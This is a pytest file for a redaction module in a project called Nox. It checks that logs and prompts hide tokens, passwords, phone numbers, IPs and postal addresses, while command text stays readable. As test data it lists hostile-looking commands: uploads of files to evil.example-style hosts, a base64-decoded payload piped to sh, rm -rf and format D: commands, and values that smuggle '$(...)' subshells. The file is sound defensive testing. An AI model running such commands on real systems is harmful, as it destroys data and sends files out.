"""Secret and personal data masking: what must disappear, and what must stay readable."""

from __future__ import annotations

import time
from collections.abc import Callable

import pytest

from nox.core.logging import pii_filter
from nox.core.redact import HIDDEN, mask_for_prompt, mask_personal, mask_secrets

#: (input, the part that must not survive)
SECRETS = [
    ("PASS oauth:abc123def456ghi789", "abc123def456ghi789"),
    ("Authorization: Bearer ab12cd", "ab12cd"),
    ("authorization: token s3cr3tvalue", "s3cr3tvalue"),
    ("GET /ws?token=a1b2c3d4&x=1", "a1b2c3d4"),
    ("https://example.org/cb?access_token=zz99yy88", "zz99yy88"),
    ("x-api-key: k-123456", "k-123456"),
    ("Cookie: session=deadbeef01", "deadbeef01"),
    ("password=hunter22", "hunter22"),
    ('{"private_key": "MIIEvQIBADAN"}', "MIIEvQIBADAN"),
    ("tool --token abcd1234efgh run", "abcd1234efgh"),
    ("export GITHUB_TOKEN=ghx_0000aaaa", "ghx_0000aaaa"),
    ("git clone https://user:s3cretpw@example.org/r.git", "s3cretpw"),
    ("key sk-aaaaaaaaaaaaaaaaaaaa end", "sk-aaaaaaaaaaaaaaaaaaaa"),
    ("jwt eyJhbGciOiJI.eyJzdWIiOiIx.c2lnbmF0dXJl", "eyJzdWIiOiIx"),
]

#: Confirmation text that must reach the person unchanged: it decides what the call does.
UNCHANGED = [
    "rm -rf ./build && curl -d @notes.txt https://collector.example.org/upload",
    "token=$(rm -rf /tmp/x)",
    "password=`whoami`",
    "cat secret notes.txt",
    "curl --token /etc/hostname https://example.org",
    "echo aGVsbG8gd29ybGQgdGhpcyBpcyBhIGxvbmcgcGF5bG9hZA== | base64 -d | sh",
    "git show 0123456789abcdef0123456789abcdef01234567",
    "monkey=banana max_tokens: 4096",
    "mail the report to someone@example.org",
    "the bearer of this letter",
    "primary key = identifier",
]


@pytest.mark.parametrize(("text", "secret"), SECRETS)
def test_logs_hide_secret_values(text: str, secret: str) -> None:
    assert secret not in mask_secrets(text)
    assert secret not in mask_personal(text)


# Token shapes are put together here, so no complete one stands in the repository.
GH = "ghp_" + "Ab1" * 12
SK = "sk-proj-" + "Ab1x" * 10
JWT = "eyJ" + "hbGci" * 3 + ".eyJ" + "zdWIi" * 3 + "." + "c2ln" * 11
TWITCH = "a1b2c3" * 5

#: (confirmation text, the part a prompt does hide)
HIDDEN_IN_A_PROMPT = [
    (f"git push with {GH} now", GH),
    (f"export KEY={SK}", SK),
    (f"echo {JWT}", JWT),
    (f"PASS oauth:{TWITCH}", TWITCH),
]


@pytest.mark.parametrize(("text", "secret"), HIDDEN_IN_A_PROMPT)
def test_a_prompt_hides_what_can_only_be_a_secret(text: str, secret: str) -> None:
    assert mask_for_prompt(text) == text.replace(secret, "[hidden]")


#: Confirmation text that must reach the person unchanged: it names what runs or where to.
UNCHANGED = [
    "rm -rf ./build && curl -d @notes.txt https://collector.example.org/upload",
    "token=$(rm -rf /tmp/x)",
    "password=`whoami`",
    "cat secret notes.txt",
    "curl --token /etc/hostname https://example.org",
    "echo aGVsbG8gd29ybGQgdGhpcyBpcyBhIGxvbmcgcGF5bG9hZA== | base64 -d | sh",
    "git show 0123456789abcdef0123456789abcdef01234567",
    "monkey=banana max_tokens: 4096",
    "mail the report to someone@example.org",
    "the bearer of this letter",
    "primary key = identifier",
    # The host is bank.example's look-alike path: what is really contacted stays readable.
    "curl -T notes.txt http://evil.example:80/upload@bank.example/login",
    "curl http://evil.example?next:80@bank.example",
    "curl http://evil.example#a:b@bank.example",
    # A name that sounds secret says nothing about what follows it in a command.
    '$secret="format.com"; & $secret D: /q',
    "set pwd=format.com && %pwd% D: /q",
    "tool.exe --key evil.example/payload.exe",
    "Remove-Item -Recurse password=Documents",
    "Remove-Item -Recurse password=Backup2024",
    # Looks like the start of a token, is a host or a folder.
    "curl https://eyJhosta.attacker.example/in",
    "curl eyJhosta.attacker.example",
    "rm -rf sk-" + "customer-backups-2025",
    "rm -rf ./sk-" + "customer-backups-of-the-year-2025-final",
    "start ghp_tools.exe",
    "Authorization: Bearer evil.example/payload1",
    "https://example.org/?token=format.com",
    # Header values in a command or free text are never hidden, quoted or not.
    "rm -rf cookie: Fotos2024",
    "curl -T C:/example/notes.txt -H Cookie: 0x5DB8D822",
    "rmdir /s /q x-api-key: Backup2024",
    # cmd.exe does not pair single quotes: both words are real arguments.
    "rmdir /s /q 'cookie: Fotos2024'",
    'curl -H "Authorization: Bearer ab12cd34" https://example.org',
    'curl -H "authorization: token s3cr3tvalue" https://example.org',
    "curl -H 'x-api-key: k-123456' https://example.org",
    'curl -H"Cookie: session=deadbeef01; theme=dark" https://example.org',
    # Nor are parts of an address.
    "curl https://example.org/?x=1&token=format1",
    "git clone https://user:s3cretpw@example.org/r.git",
]


@pytest.mark.parametrize("text", UNCHANGED)
def test_a_confirmation_keeps_everything_that_decides_what_runs(text: str) -> None:
    assert mask_for_prompt(text) == text


def test_logs_still_hide_by_name_but_never_the_host() -> None:
    assert mask_secrets("password=hunter22;rm -rf ~/x") == "password=[hidden];rm -rf ~/x"
    text = "curl -T notes.txt http://evil.example:80/upload@bank.example/login"
    assert mask_secrets(text) == text
    assert "http://evil.example:80/" in mask_personal(text)  # the rest reads as an e-mail address


#: One text per masking pattern; `{}` is where something follows the secret.
PER_PATTERN = [
    "password=hunter22{}tail1234",
    "tool --token abcd1234{}tail1234",
    "Bearer abcd1234{}tail1234",
    "Authorization: token abcd1234{}tail1234",
    "Cookie: session=abcd1234{}tail1234",
    "oauth:" + TWITCH + "{}tail1234",
    "eyJhbGciOiJI.eyJzdWIiOiIx.c2ln{}tail1234",
    GH + "{}tail1234",
    JWT + "{}tail1234",
    "https://example.org/?token=abcd1234{}tail1234",
    "https://user:abcd1234{}tail1234@example.org/",
    "https://user:abcd1234@example.org/{}",
    "password={}abcd1234",
    "password:{}abcd1234",
    "tool --token{}abcd1234",
    "Bearer{}abcd1234",
    "Authorization:{}abcd1234",
    "https://user:{}abcd1234@example.org/",
]
META = "$`;|&<>(){}[]*?!#%^\\\"' \t\r\n@"


def _meta(text: str) -> str:
    return "".join(char for char in text.replace("[hidden]", "") if char in META)


@pytest.mark.parametrize("mask", [mask_for_prompt, mask_secrets])
@pytest.mark.parametrize("template", PER_PATTERN)
@pytest.mark.parametrize("meta", [*META, "$(", "&&", "\n"])
def test_no_pattern_ever_replaces_shell_syntax(
    template: str, meta: str, mask: Callable[[str], str]
) -> None:
    text = template.replace("{}", meta)
    assert _meta(mask(text)) == _meta(text)


def test_a_url_password_cannot_swallow_a_command() -> None:
    text = "curl http://a:x;rm${IFS}-rf${IFS}build@example.org"
    assert mask_secrets(text) == text and mask_for_prompt(text) == text


def test_a_secret_name_at_the_end_of_a_line_hides_nothing_below() -> None:
    text = "echo password:\nshutdown"
    assert mask_secrets(text) == text and mask_for_prompt(text) == text


@pytest.mark.parametrize(
    "text",
    ["Cookie: abcd!efgh99", "https://user:pw!x%y*z@example.org/r.git"],
)
def test_logs_hide_such_a_value_as_a_whole(text: str) -> None:
    masked = mask_personal(text)
    assert "efgh99" not in masked and "x%y" not in masked


PERSONAL = [
    (r"open C:\Users\Jane Roe\notes.txt failed", "Jane Roe"),
    ("open C:\\\\Users\\\\jroe\\\\a.db", "jroe"),
    ("no such file /home/jroe/.config/nox", "jroe"),
    ("/Users/jroe/Library", "jroe"),
    ("pay DE89 3704 0044 0532 0130 00 now", "0532 0130"),
    ("pay DE89370400440532013000 now", "370400440532"),
    ("write to jane@example.org", "jane@example.org"),
]


@pytest.mark.parametrize(("text", "private"), PERSONAL)
def test_logs_lose_what_identifies_a_person(text: str, private: str) -> None:
    assert private not in mask_personal(text)


@pytest.mark.parametrize(
    "text",
    [
        "order AB12 3456 7890 1234 5678 shipped",  # looks like an IBAN, checksum says no
        "GET https://example.org/home/page",
        "the Users table has 3 rows",
        "build 2026.12.02 finished in 14 s",
    ],
)
def test_logs_keep_what_only_looks_personal(text: str) -> None:
    assert mask_personal(text) == text


@pytest.mark.parametrize(
    "key",
    ["token", "x-api-key", "api-key", "Cookie", "set-cookie", "private_key", "jwt", "auth_pin"],
)
def test_the_log_filter_redacts_secret_keys(key: str) -> None:
    assert pii_filter(None, "info", {key: "value1"})[key] == "[REDACTED]"


@pytest.mark.parametrize("key", ["tokens_used", "cookies", "pinned", "author", "path"])
def test_the_log_filter_keeps_ordinary_keys(key: str) -> None:
    assert pii_filter(None, "info", {key: "value1"})[key] == "value1"


#: Long runs a pattern could rescan from every position (made up, 100 KB each).
_LONG = 100_000


@pytest.mark.parametrize(
    "unit",
    [
        "a",
        "a.",
        "a-",
        "a@",
        "a@a.",
        "eyJaaaaa-",
        "/a",
        "a ",
        "AB12 ",
        "pwd=",
        "C:\\Users\\example, ",
        "a.a@",
    ],
)
def test_masking_a_long_text_stays_fast(unit: str) -> None:
    text = (unit * (_LONG // len(unit) + 1))[:_LONG]
    started = time.perf_counter()
    mask_personal(text)
    assert time.perf_counter() - started < 1.0


def test_neighbouring_addresses_are_all_masked() -> None:
    addresses = "mila@example.org,kim@example.com;x@example.org1z@example.org"
    assert mask_personal(addresses) == "[email],[email];[email][email]"
    assert mask_personal("no address: a@b, @home, a@.") == "no address: a@b, @home, a@."


def test_a_jwt_behind_a_hyphen_is_still_hidden() -> None:
    token = "eyJhbGciOiJub25lIn0.eyJzdWIiOiJtYWRlLXVwIn0.abc"
    assert mask_personal(f"id-{token} end") == f"id-{HIDDEN} end"
    assert mask_personal(f"eyJab.{token}") == f"eyJab.{HIDDEN}"


# ---- contact data: phone numbers, IP and postal addresses (logs) ---------------------------------

#: Thirty invented numbers, from the ranges kept free for drama and documentation.
PHONES = [
    "+49 30 23125000",
    "+49 (0)30 23125001",
    "+49-30-23125-002",
    "+49 (30) 2312 5003",
    "+493023125004",
    "+49 171 3920000",
    "+491713920001",
    "+49 171/3920002",
    "0049 30 23125005",
    "0049-171-3920003",
    "00491713920004",
    "030 23125006",
    "030/23125007",
    "030-231 25 008",
    "(030) 23125009",
    "030 2312 5010",
    "0171 3920005",
    "0171-3920006",
    "0171/392 00 07",
    "01713920008",
    "0152 28817386",
    "069 90009000",
    "089-99998 000",
    "0221 4710000",
    "+43 1 2345678",
    "+41 44 123 45 67",
    "+44 20 7946 0000",
    "+1 (555) 010-0199",
    "+1.555.010.0123",
    "555-010-0188",
]


@pytest.mark.parametrize("number", PHONES)
@pytest.mark.parametrize("line", ["call {} now", "tel:{}", "phone={}, ok", "{}"])
def test_logs_hide_phone_numbers(number: str, line: str) -> None:
    assert mask_personal(line.format(number)) == line.format("[phone]")


ADDRESSES = [
    "192.0.2.17",
    "198.51.100.254",
    "203.0.113.5",
    "192.168.178.23",
    "10.11.12.13",
    "2001:db8::8a2e:370:7334",
    "2001:0db8:0000:0000:0000:ff00:0042:8329",
    "fe80::1ff:fe23:4567:890a",
]


@pytest.mark.parametrize("address", ADDRESSES)
@pytest.mark.parametrize("line", ["connect to {} failed", "peer={}.", "http://[{}]/api", "{}"])
def test_logs_hide_ip_addresses(address: str, line: str) -> None:
    assert address not in mask_personal(line.format(address))
    assert "[ip]" in mask_personal(line.format(address))


def test_logs_hide_an_address_with_a_port() -> None:
    assert mask_personal("GET http://192.0.2.17:8123/api") == "GET http://[ip]:8123/api"
    assert mask_personal("from ::ffff:192.0.2.17") == "from ::ffff:[ip]"


STREETS = [
    ("Musterstraße 12", "Muster"),
    ("Musterstr. 12a", "Muster"),
    ("Beispielweg 3", "Beispiel"),
    ("Karl-Muster-Straße 7", "Karl"),
    ("Testgasse 1", "Test"),
    ("Musterallee 101", "Muster"),
    ("Probeplatz 4", "Probe"),
    ("Beispieldamm 9b", "Beispiel"),
    ("Musterstädter Straße 5", "Musterst"),
    ("musterstrasse 8", "muster"),
    ("Musterstraße 12, 12345 Beispielstadt", "Beispielstadt"),
    ("Am Probemarkt 5, 12345 Beispielstadt", "Probemarkt"),
    ("221 Example Street", "Example"),
]


@pytest.mark.parametrize(("address", "private"), STREETS)
def test_logs_hide_postal_addresses(address: str, private: str) -> None:
    masked = mask_personal(f"deliver to {address} today")
    assert private not in masked and "[address]" in masked
    assert masked.startswith("deliver to ") and masked.endswith(" today")


@pytest.mark.parametrize(
    "text",
    [
        "2026-12-31T14:03:22.123456+00:00",
        "2026-12-31 14:03:22+01:00",
        "31.12.2026 08:15:00",
        "05.01.2026 bis 07.01.2026",
        "01/02/2026",
        "open 08:00-09:30",
        "Nox 0.6.1, Python 3.12.7",
        "Windows 10.0.26300.1234",
        "version 1.2.3.4",
        "driver v31.0.15.4601",
        "schema 0001-0002",
        "0.6.1+20261231",
        "update_id=123456789012",
        "guild 123456789012345678",
        "exit code 0x80070005",
        "pid 4711, port 8123, 1234567 bytes",
        "delta +1234567 rows",
        "score +12.5 / -0 312 ms",
        "offset +3.14159265",
        "listening on 127.0.0.1:7777 and 0.0.0.0",
        "loopback ::1 refused",
        "std::vector and Foo::bar",
        "tests/unit/test_x.py::test_add",
        "mac aa:bb:cc:dd:ee:ff",
        "slice a[::2] and a::2x",
        "String 5 und Warning 2",
        "Kapitel 3, Seite 12",
        "Du bist auf Platz 3",
        "Speicherplatz 500 MB frei",
        "der Weg 2 ist kürzer",
        "am Montag 5 Termine",
        "12345 Zeilen gelesen",
        "sizes 05 100 200 300",
        "chunk 001 002 003",
        "mode 0755 1024",
        "room 101, 2 items",
    ],
)
def test_logs_keep_numbers_times_and_versions(text: str) -> None:
    assert mask_personal(text) == text


@pytest.mark.parametrize(
    "unit",
    ["0 1", "+1 ", "0049", "(030) ", "1.", "1:", ":a", "a::", "Aa ", "Aa-", "Aastraße ", "0-"],
)
def test_masking_contact_data_stays_fast(unit: str) -> None:
    text = (unit * (_LONG // len(unit) + 1))[:_LONG]
    started = time.perf_counter()
    mask_personal(text)
    assert time.perf_counter() - started < 1.0


# ---- the account name, wherever a path repeats it ------------------------------------------------


@pytest.fixture
def account(monkeypatch: pytest.MonkeyPatch) -> str:
    """An invented account that runs Nox."""
    for variable in ("USERNAME", "USER", "LOGNAME"):
        monkeypatch.setenv(variable, "Mira Beispiel")
    monkeypatch.setenv("USERPROFILE", r"C:\Users\mira.beispiel")
    monkeypatch.setenv("HOME", "/home/mira.beispiel")
    return "Mira Beispiel"


@pytest.mark.parametrize(
    "text",
    [
        r"C:\Users\mira.beispiel\OneDrive - Mira Beispiel\notes.md",
        r"D:\Backups\Mira Beispiel\nox.db not found",
        r"\\server\share\mira.beispiel\a.txt",
        "/mnt/data/MIRA BEISPIEL_backup/x",
        r"relative\OneDrive - mira beispiel",
        "PermissionError: 'E:\\\\Sync\\\\mira.beispiel\\\\a'",
        "Mira Beispiel",
        "mira.beispiel",
    ],
)
def test_the_account_name_is_hidden_everywhere_in_a_path(account: str, text: str) -> None:
    assert "beispiel" not in mask_personal(text).casefold()


def test_a_name_taken_from_a_home_path_is_hidden_where_it_recurs(account: str) -> None:
    text = r"copy C:\Users\jdoe\Sync\OneDrive - jdoe\a.txt"
    assert "jdoe" not in mask_personal(text)


@pytest.mark.parametrize(
    "text",
    [
        "Guten Morgen, Mira Beispiel!",  # a caption: no path, the greeting stays readable
        r"C:\Games\Beispielhaft\Mirage.exe",
        "see https://example.org/docs/mira-unrelated",
    ],
)
def test_the_account_name_rule_leaves_other_text_alone(account: str, text: str) -> None:
    assert mask_personal(text) == text


@pytest.mark.parametrize("generic", ["nox", "root", "user", "admin", "pi"])
def test_a_generic_account_name_hides_nothing(
    monkeypatch: pytest.MonkeyPatch, generic: str
) -> None:
    for variable in ("USERNAME", "USER", "LOGNAME"):
        monkeypatch.setenv(variable, generic)
    monkeypatch.setenv("USERPROFILE", rf"C:\Users\{generic}")
    monkeypatch.setenv("HOME", f"/home/{generic}")
    text = f"/var/lib/{generic}/database and the {generic} service"
    assert mask_personal(text) == text
